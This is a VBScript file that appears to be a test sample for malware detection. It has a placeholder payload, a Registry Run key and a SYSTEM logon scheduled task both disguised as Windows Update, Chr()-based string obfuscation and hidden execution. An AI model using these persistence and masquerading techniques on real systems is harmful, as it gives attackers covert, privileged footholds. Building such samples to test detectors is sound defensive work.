' Suspicious VBScript - persistence combined with execution
' Persistence (Registry Run key + Scheduled Task) + Execution (HIGH/CRITICAL through correlation)

Dim shell, fso, payloadPath
Set shell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' Stage 1: Write payload
payloadPath = "C:\Temp\updater.exe"
Dim stream
Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.Write Array(0x90, 0x90, 0xC3)  ' NOP; RET
stream.SaveToFile payloadPath, 2
stream.Close

' Stage 2: Persistence - Registry Run key
shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdate", payloadPath, "REG_SZ"

' Stage 3: Persistence - Scheduled Task
shell.Run "schtasks /create /tn ""Windows Update"" /tr """ & payloadPath & """ /sc onlogon /ru SYSTEM", 0, True

' Obfuscation: character reconstruction
Dim obfuscated
obfuscated = Chr(99) & Chr(97) & Chr(108) & Chr(99) & Chr(46) & Chr(101) & Chr(120) & Chr(101)
obfuscated = obfuscated & Chr(32) & Chr(47) & Chr(99) & Chr(32) & Chr(99) & Chr(97) & Chr(108) & Chr(99) & Chr(46) & Chr(101) & Chr(120) & Chr(101)

' Stage 4: Execute
shell.Run payloadPath, 0, False